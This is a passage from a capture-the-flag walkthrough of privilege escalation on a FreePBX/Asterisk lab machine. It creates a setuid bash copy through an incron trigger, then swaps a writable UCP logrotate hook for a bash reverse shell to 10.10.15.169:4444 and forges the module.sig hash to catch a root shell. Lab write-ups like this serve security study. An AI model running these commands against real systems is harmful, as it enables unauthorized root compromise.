cp /bin/bash /home/asterisk/0xdf
chmod 6777 /home/asterisk/0xdf
```

I’m writing this to `/home/asterisk` because I lost a bunch of time playing with other places. `/tmp` has private tmps enabled, so the exploit can write a new file there, but my shell as the asterisk user can’t access or see it.

I’ll write to the file to trigger the incron:

```
[asterisk@connected /]$ echo "Restart" >> /var/spool/asterisk/sysadmin/dahdi_restart
```

After about 20 seconds, it’s there:

```
[asterisk@connected asterisk]$ ls -l 0xdf 
-rwsrwsrwx 1 root root 964536 Dec  6 01:43 0xdf
```

I’ll get a shell as root (with `-p` to not drop privs):

```
[asterisk@connected asterisk]$ ./0xdf -p
0xdf-4.2# 
```

### via sysadmin_manager Hook

The User Control Panel (UCP) from earlier is a FreePBX module, and like other modules it comes with a `hooks` directory of scripts that `sysadmin_manager` can run.

Writing to a file in `/var/spool/asterisk/incron` will call `sysadmin_manager <filename>`:

```bash
/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

I abused this above for command injection, but here I can abuse the real path. If I write `ucp.<name>`, it will try to run `/var/www/html/admin/modules/ucp/hooks/<name>`. The `logrotate` hook is there, and it’s writable:

```swift
[asterisk@connected asterisk]$ find /var/www/html/admin/modules/ucp/hooks/ -writable -type f
/var/www/html/admin/modules/ucp/hooks/logrotate
```

So I’ll replace that file with a reverse shell:

```ruby
[asterisk@connected hooks]$ mv logrotate logrotate.bk
[asterisk@connected hooks]$ echo -e '#!/bin/bash\n\nbash -i >& /dev/tcp/10.10.15.169/4444 0>&1' > logrotate
[asterisk@connected hooks]$ chmod +x logrotate
```

The hook won’t run unless the signature matches the entry in `/var/www/html/admin/modules/ucp/module.sig`:

```
[asterisk@connected asterisk]$ cat /var/www/html/admin/modules/ucp/module.sig | grep logrotate
hooks/logrotate = a8ed4f168fa04f0ff884079ad214e854004b9a5511d26c6c9f6080daaf590781
```

The asterisk user can modify that file as well, so I’ll update the signature:

```swift
[asterisk@connected hooks]$ NEW_HASH=$(sha256sum /var/www/html/admin/modules/ucp/hooks/logrotate | awk '{print $1}')
[asterisk@connected hooks]$ sed -i "s/hooks\/logrotate = .*/hooks\/logrotate = $NEW_HASH/" /var/www/html/admin/modules/ucp/module.sig
[asterisk@connected hooks]$ cat /var/www/html/admin/modules/ucp/module.sig | grep logrotate
hooks/logrotate = 18c75f61b66c8309cd91d2bcace13895978e0356166b12e971e3b288a6b903ce
[asterisk@connected hooks]$ echo $NEW_HASH
18c75f61b66c8309cd91d2bcace13895978e0356166b12e971e3b288a6b903ce
```

Now I trigger the incron:

```
[asterisk@connected hooks]$ touch /var/spool/asterisk/incron/ucp.logrotate
```

Almost instantly I get a shell at my listening `nc` as root:

```
oxdf@hacky$ nc -lnvp 4444
Listening on 0.0.0.0 4444
Connection received on 10.129.245.100 59140
bash: no job control in this shell
______                   ______ ______ __   __
|  ___|                  | ___ \| ___ \\ \ / /
| |_    _ __   ___   ___ | |_/ /| |_/ / \ V / 
|  _|  | '__| / _ \ / _ \|  __/ | ___ \ /   \ 
| |    | |   |  __/|  __/| |    | |_/ // /^\ \
\_|    |_|    \___| \___|\_|    \____/ \/   \/
...[snip]...
[root@connected /]#
```
